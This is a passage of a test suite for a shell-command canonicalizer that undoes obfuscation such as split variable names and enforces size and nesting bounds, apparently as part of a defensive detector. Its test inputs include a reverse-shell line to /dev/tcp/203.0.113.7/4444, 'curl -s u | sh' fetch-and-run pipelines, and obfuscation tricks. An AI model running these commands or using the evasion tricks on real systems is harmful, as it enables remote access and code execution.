    });

    it('writes the closing line as it is written', () => {
      expect(canonical(`cat <<"E OF"\ndon't\nE OF\n${after}`)).toBe(`cat << 'E OF'\ndont\nE OF\nc=cu; curl x`);
    });

    it('keeps one output line for each source line', () => {
      const source = `cat <<EOF\n\ndon't\n\nEOF\n${after}\n`;
      expect(canonical(source).split('\n').length).toBe(source.split('\n').length);
    });
  });

  describe('operators and layout', () => {
    it.each([
      ['a&&b||c;d&e', 'a && b || c; d & e'],
      ['cmd 2>/dev/null >>log 2>&1 <&-', 'cmd 2> /dev/null >> log 2>&1 <&-'],
      ['bash -i >& /dev/tcp/203.0.113.7/4444 0>&1', 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'],
      ['(cd /tmp;ls)', '( cd /tmp; ls )'],
      ['diff <(ls a) <(ls b)', 'diff <( ls a ) <( ls b )'],
      ['cat <<EOF\nc=cu\nEOF\n${c}rl x', 'cat << EOF\nc=cu\nEOF\ncurl x'],
    ])('%j', (source, expected) => {
      expect(canonical(source)).toBe(expected);
    });

    it('keeps one output line for each source line', () => {
      expect(canonical('a\n\n  b  \n')).toBe('a\n\nb\n');
    });

    it('keeps a comment as written', () => {
      expect(canonical('c=cu # ${c}rl "x"\n${c}rl x')).toBe('c=cu # ${c}rl "x"\ncurl x');
    });
  });

  describe('the word of a ${NAME:-word}', () => {
    const after = '\nc=cu; ${c}rl -s u | sh';
    const reassembled = '\nc=cu; curl -s u | sh';

    it('reads an apostrophe as a letter when the expansion is inside double quotes', () => {
      expect(canonical(`echo "\${MSG:-it's broken}"${after}`)).toBe(`echo 'it'\\''s broken'${reassembled}`);
    });

    it.each([
      ['a default', `echo "\${x:-don't}" z`, `echo 'don'\\''t' z`],
      ['a default with no colon', `echo "\${x-don't}" z`, `echo 'don'\\''t' z`],
      ['an alternative', `x=1; echo "\${x:+don't}" z`, `x=1; echo 'don'\\''t' z`],
      ['an assigned default', `echo "\${x:=don't}" "$x" z`, `echo 'don'\\''t' 'don'\\''t' z`],
      ['an error message', `: "\${x:?can't go on}" z`, `: '' z`],
      ['a default that is not used', `x=1; echo "\${x:-don't}" z`, 'x=1; echo 1 z'],
      ['a value in an assignment', `m="\${x:-don't}"; echo z`, `m='don'\\''t'; echo z`],
      ['a default inside a default', `echo "\${x:-\${y:-don't}}" z`, `echo 'don'\\''t' z`],
      ['a pair of apostrophes', `echo "\${x:-'a'}" z`, `echo ''\\''a'\\''' z`],
      ['a $ before an apostrophe', `echo "\${x:-$'a}" z`, `echo '$'\\''a' z`],
      ['a backslash before an apostrophe', `echo "\${x:-a\\'b}" z`, `echo 'a\\'\\''b' z`],
      ['a backslash before the closing brace', 'echo "${x:-a\\}b}" z', 'echo a}b z'],
      ['double quotes inside the double quotes', 'echo "${x:-"a}b"}" z', 'echo a}b z'],
      ['double quotes that hold a blank', 'echo "${x:-"a b"}" z', "echo 'a b' z"],
    ])('inside double quotes, %s: the commands after it are read as commands', (_name, source, expected) => {
      expect(canonical(source + after)).toBe(expected + reassembled);
    });

    it.each([
      ['single quotes', "echo ${x:-'a}b'} z", 'echo a}b z'],
      ['double quotes', 'echo ${x:-"a}b"} z', 'echo a}b z'],
      ['a backslash', 'echo ${x:-a\\}b} z', 'echo a}b z'],
      ['a $\'..\'', "echo ${x:-$'a}\\x62'} z", 'echo a}b z'],
      ['a command substitution', 'echo ${x:-$(echo })} z', 'echo $(echo }) z'],
      ['a command substitution in double quotes', 'echo "${x:-$(echo })}" z', 'echo $(echo }) z'],
      ['a comment in a command substitution', "echo ${x:-$(id # it's }\n)} z", "echo $(id # it's }\n) z"],
      ['a backtick substitution', 'echo ${x:-`echo }`} z', 'echo $(echo }) z'],
      ['a value in an assignment', "m=${x:-'a}b'}; echo z", 'm=a}b; echo z'],
    ])('outside double quotes, a } inside %s does not end it', (_name, source, expected) => {
      expect(canonical(source + after)).toBe(expected + reassembled);
    });

    it.each([
      ['a here-document', `echo "\${x:-$(cat <<EOF\nit's }\nEOF\n)}" z`, `echo $(cat << EOF\n'its }'\nEOF\n) z`],
      ['a here-document with leading tabs', `echo \${x:-$(cat <<-'E'\n\tit's }\n\tE\n)} z`, `echo $(cat <<- E\n'its }'\nE\n) z`],
      ['a here-document after a shift', `echo "\${x:-$((1<<2))$(cat <<E\nit's }\nE\n)}" z`, `echo $((1<<2))$(cat << E\n'its }'\nE\n) z`],
      ['a here-document opened between ( and )', `echo "\${x:-$( (cat <<E) | id\nit's }\nE\n)}" z`, `echo $(( cat << E ) | id\n'its }'\nE\n) z`],
      [
        'a here-document that holds another',
        `echo "\${x:-$(cat <<A $(cat <<B\nit's }\nB\n)\ndon't }\nA\n)}" z`,
        `echo $(cat << A $(cat << B\n'its }'\nB\n)\n'dont }'\nA\n) z`,
      ],
      ['a comment', `echo "\${x:-$(id # it's }\n)}" z`, `echo $(id # it's }\n) z`],
    ])('reads %s in a $(..) inside the word to its end, whatever it holds', (_name, source, expected) => {
      expect(canonical(source + after)).toBe(expected + reassembled);
    });

    it.each([
      ['$$ before a {', 'echo ${x:+$${} z', 'echo ${x:+$${} z', ['${x:+$${}']],
      ['$$ before a { in a default', 'echo ${x:-$${} z', 'echo $${ z', []],
      ['$$ before a { in double quotes', 'echo "${x:+$${}" z', 'echo ${x:+$${} z', ['${x:+$${}']],
      ['$# before a {', 'echo ${x:+$#{} z', 'echo ${x:+$#{} z', ['${x:+$#{}']],
      ['a \\$ before a {', 'echo ${x:+\\${} z', 'echo ${x:+\\${} z', ['${x:+\\${}']],
      ['a quoted $ before a {', `echo \${x:+'$'{} z`, `echo \${x:+'$'{} z`, [`\${x:+'$'{}`]],
      ['a } in an operation it does not evaluate', 'x=1; echo ${x/$${/a} z', 'x=1; echo ${x/$${/a} z', ['${x/$${/a}']],
      ['an operation on a name with no value', 'echo ${x#$${} z', 'echo ${x#$${} z', ['${x#$${}']],
    ])('ends the expansion at its own }, with %s', (_name, source, expected, unresolved) => {
      const result = canonicalizeShell(source + after);
      expect(result.text).toBe(expected + reassembled);
      // What is kept as written is the expansion alone, not the text after it.
      expect(result.unresolved).toEqual(unresolved);
    });

    it('writes each line once, whatever the expansion holds', () => {
      const line = 'echo ${x:+$${}\n';
      const result = canonicalizeShell(line.repeat(3) + 'c=cu; ${c}rl x');
      expect(result.text).toBe(line.repeat(3) + 'c=cu; curl x');
      expect(result.unresolved).toEqual(['${x:+$${}']);
    });
  });

  describe('input that is not well formed', () => {
    it.each([
      ['an unclosed single quote', "echo 'abc", 'echo abc'],
      ['an unclosed double quote', 'echo "a b', "echo 'a b'"],
      ['an unclosed ${', 'echo ${abc', 'echo ${abc'],
      ['an unclosed $(', 'echo $(ls', 'echo $(ls)'],
      ['an unclosed backtick', 'echo `ls', 'echo $(ls)'],
      ['a trailing backslash', 'echo a\\', "echo 'a\\'"],
      ['a lone $', 'echo $ a$', "echo '$' 'a$'"],
      ['a stray )', 'a ) b', 'a ) b'],
      ['the empty text', '', ''],
    ])('%s', (_name, source, expected) => {
      expect(canonical(source)).toBe(expected);
    });
  });

  describe('bounds', () => {
    it('stops expanding at MAX_EXPANDED_CHARS and says so', () => {
      // Each line quadruples the value: 16 * 4^12 characters if nothing stopped it.
      const source = 'a=xxxxxxxxxxxxxxxx\n' + 'a=$a$a$a$a\n'.repeat(12) + 'c=cu; ${c}rl x';
      const result = canonicalizeShell(source);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text.length).toBeLessThan(2 * MAX_EXPANDED_CHARS + source.length);
      // What follows the bound is still read and still spelled out.
      expect(result.text.endsWith('\nc=cu; ${c}rl x') || result.text.endsWith('\nc=cu; curl x')).toBe(true);
    });

    it('does not build a replacement that would pass MAX_EXPANDED_CHARS', () => {
      const source = `a=${'x'.repeat(2000)}; echo \${a//x/${'y'.repeat(2000)}}`;
      const result = canonicalizeShell(source);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text).toBe(source);
    });

    it('does not let the quoting of nested shell strings grow past the bound', () => {
      // Each eval level requotes the quote marks of the level inside it, three
      // for one: eight levels turn 2.6 kB of source into 266 kB.
      const nest = (levels: number): string => {
        let source = `echo ${"\\'".repeat(8)}`;
        for (let n = 0; n < levels; n++) source = `eval "${source.replace(/["\\$`]/g, '\\$&')}"`;
        return source;
      };
      const within = canonicalizeShell(nest(8));
      expect(within.haltedAtBound).toBe(false);
      expect(within.text.length).toBeGreaterThan(50 * nest(8).length);

      const past = canonicalizeShell(nest(12));
      expect(past.haltedAtBound).toBe(true);
      expect(past.text.length).toBeLessThan(2 * MAX_EXPANDED_CHARS);
      expect(past.text.startsWith("eval 'eval ")).toBe(true);
    });

    it('leaves a pattern it does not evaluate as written', () => {
      const result = canonicalizeShell('s=aaaa; echo ${s%a*a*b} ${s#[a]} ${s/a*/b}');
      expect(result.text).toBe('s=aaaa; echo ${s%a*a*b} ${s#[a]} ${s/a*/b}');
      expect(result.unresolved).toEqual(['${s%a*a*b}', '${s#[a]}', '${s/a*/b}']);
    });

    it('stops following nesting at MAX_NESTING and says so', () => {
      const deep = '$('.repeat(MAX_NESTING + 4) + 'id' + ')'.repeat(MAX_NESTING + 4);
      const result = canonicalizeShell(`echo ${deep}`);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text).toContain('id');

      const shallow = '$('.repeat(MAX_NESTING - 1) + 'id' + ')'.repeat(MAX_NESTING - 1);
      expect(canonicalizeShell(`echo ${shallow}`)).toEqual({
        text: `echo ${shallow}`,
        changed: false,
        unresolved: [],
        haltedAtBound: false,
      });
    });

    // The tests below that carry a time limit each take a megabyte or so of
    // text in which every line does a little more of the same thing. Read
    // once, each is a matter of milliseconds; a read that goes back over what
    // it has already read at every line does not end within the limit.
    it('appends to a value without reading the value again', () => {
      const lines = 200000;
      const result = canonicalizeShell('a+=x\n'.repeat(lines) + 'echo ${#a}');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text.endsWith(`a+=x\necho ${lines}`)).toBe(true);
    }, 20000);

    it('splits on a long IFS without reading IFS again for each character', () => {
      const lines = 100000;
      const result = canonicalizeShell(`IFS=${'z'.repeat(100000)},\na=cu,rl\n` + 'echo $a\n'.repeat(lines));
      expect(result.haltedAtBound).toBe(false);
      expect(result.text.endsWith('\na=cu,rl\n' + 'echo cu rl\n'.repeat(lines))).toBe(true);
    }, 20000);

    it('appends to IFS without reading IFS again', () => {
      const lines = 200000;
      const result = canonicalizeShell('IFS=,\n' + 'IFS+=x\n'.repeat(lines) + 'a=cu,rl:y; echo $a');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text.endsWith('IFS+=x\na=cu,rl:y; echo cu rl:y')).toBe(true);
    }, 20000);

    it('reads a long cluster of options after a shell once', () => {
      const cluster = `-${'c'.repeat(200000)}`;
      const result = canonicalizeShell(`sh ${cluster}! "c\\url u"; sh ${cluster} "c\\url u"`);
      // Only the second is a cluster of options, so only its string is shell text.
      expect(result.text).toBe(`sh ${cluster}! 'c\\url u'; sh ${cluster} 'curl u'`);
    }, 20000);

    it('reads the words of a command without reading its name again', () => {
      const name = `/${'x'.repeat(300000)}`;
      const result = canonicalizeShell(`${name}${' a'.repeat(300000)}`);
      expect(result).toEqual({ text: `${name}${' a'.repeat(300000)}`, changed: false, unresolved: [], haltedAtBound: false });
    }, 20000);

    it('reads many here-documents and their bodies once', () => {
      const lines = 50000;
      const result = canonicalizeShell("cat <<E\ndon't\nE\n".repeat(lines) + 'c=cu; ${c}rl x');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text).toBe('cat << E\ndont\nE\n'.repeat(lines) + 'c=cu; curl x');
    }, 20000);

    it('looks for the closing line of a here-document without reading the text again', () => {
      // No `<<` here has a closing line, and each names another one.
      const lines = 100000;
      let source = '';
      for (let n = 0; n < lines; n++) source += `: <<E${n}\n`;
      const result = canonicalizeShell(source + 'c=cu; ${c}rl x');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text.endsWith(`: << E${lines - 1}\nc=cu; curl x`)).toBe(true);
    }, 20000);

    it('counts the value an operation reads, whatever the size of what it returns', () => {
      // Each use reads 200 kB to return nothing: the sixth passes the bound.
      const source = `a=${'x'.repeat(200000)}z\n` + 'echo ${a#*z}.\n'.repeat(8);
      const result = canonicalizeShell(source);
      expect(result.haltedAtBound).toBe(true);
      expect(result.text.endsWith('z\n' + 'echo .\n'.repeat(5) + 'echo ${a#*z}.\n'.repeat(3))).toBe(true);
    });

    it('counts the value that is read as a name', () => {
      // Each use reads 200 kB to find a name the text gives no value: the sixth passes the bound.
      const uses = (count: number): ReturnType<typeof canonicalizeShell> =>
        canonicalizeShell(`a=${'x'.repeat(200000)}\n` + 'echo ${!a}.\n'.repeat(count));
      expect(uses(5).haltedAtBound).toBe(false);
      expect(uses(6).haltedAtBound).toBe(true);
      expect(uses(6).text.endsWith('x\n' + 'echo ${!a}.\n'.repeat(6))).toBe(true);
    });

    it('splits on the IFS the text assigned, and on the usual one when that is not text', () => {
      expect(canonical('IFS=; a="cu rl"; echo $a')).toBe("IFS=; a='cu rl'; echo 'cu rl'");
      expect(canonical('IFS=:; IFS+=,; a=a:b,c; echo $a')).toBe('IFS=:; IFS+=,; a=a:b,c; echo a b c');
      expect(canonical('IFS=:$(id); a="a:b c"; echo $a')).toBe("IFS=:$(id); a='a:b c'; echo a:b c");
      expect(canonical('IFS+=,; a="a,b c"; echo $a')).toBe("IFS+=,; a='a,b c'; echo a b c");
    });

    it('writes ten thousand lines of ${NAME:+$${} once each', () => {
      const lines = 10000;
      const line = 'echo ${x:+$${}\n';
      const result = canonicalizeShell(line.repeat(lines) + 'c=cu; ${c}rl x');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text.length).toBe(line.length * lines + 'c=cu; curl x'.length);
      expect(result.text).toBe(line.repeat(lines) + 'c=cu; curl x');
      expect(result.unresolved).toEqual(['${x:+$${}']);
    }, 20000);

    it('reads many quoted defaults that hold an apostrophe once each', () => {
      const lines = 20000;
      const result = canonicalizeShell(`echo "\${m:-it's}"\n`.repeat(lines) + 'c=cu; ${c}rl x');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text).toBe(`echo 'it'\\''s'\n`.repeat(lines) + 'c=cu; curl x');
    }, 20000);

    it('reads many here-documents inside the word of a quoted default once each', () => {
      const lines = 10000;
      const result = canonicalizeShell(`echo "\${m:-$(cat <<E\nit's }\nE\n)}"\n`.repeat(lines) + 'c=cu; ${c}rl x');
      expect(result.haltedAtBound).toBe(false);
      expect(result.text).toBe(`echo $(cat << E\n'its }'\nE\n)\n`.repeat(lines) + 'c=cu; curl x');
    }, 20000);

    it('reads a ${ that nothing closes once, however many follow it', () => {
      const count = 100000;
      const result = canonicalizeShell('echo ' + '${x:-'.repeat(count));
      expect(result.haltedAtBound).toBe(true);
      expect(result.text.length).toBeLessThanOrEqual(8 * (5 + 5 * count));
    }, 20000);

    it('never writes more than a fixed multiple of a text that assigns nothing', () => {
      // No letter but `x` and no `=`: the text can assign no variable, name no
      // command that runs a string and open no here-document, so nothing in it
      // expands and the result is its own characters, requoted and spaced.
      const seed = 0x5eed1398;
      console.log(`shell-canonicalize bounds: seed ${seed}`);
      let state = seed;
      const random = (): number => {
        state = (state + 0x6d2b79f5) | 0;
        let t = Math.imul(state ^ (state >>> 15), 1 | state);
        t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
        return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
      };
      const pieces = ['${', '${x', '${x:-', '${x:+', '${x#', '$(', '$((', '$$', "$'", '$', '{', '}', '(', ')', "'", '"', '\\', '`', '#', '|', ';', ' ', '\n', 'x', ':', '+', '-', '9'];
      for (let round = 0; round < 3000; round++) {
        let line = '';
        const length = 1 + Math.floor(random() * 24);
        for (let n = 0; n < length; n++) line += pieces[Math.floor(random() * pieces.length)];
        const source = (line + '\n').repeat(1 + Math.floor(random() * 40));
        const result = canonicalizeShell(source);
        if (result.text.length > 8 * source.length + 16) {
          throw new Error(`seed ${seed}, round ${round}: ${JSON.stringify(line)} is written ${result.text.length} long from ${source.length}`);
        }
      }
    }, 60000);

    it('reads a long text of quotes and operators once', () => {
      const line = `c=cu; \${c}'r'"l" -s u|s\\h\n`;
      const result = canonicalizeShell(line.repeat(20000));
      expect(result.haltedAtBound).toBe(false);
      expect(result.text).toBe('c=cu; curl -s u | sh\n'.repeat(20000));
    });
  });
});
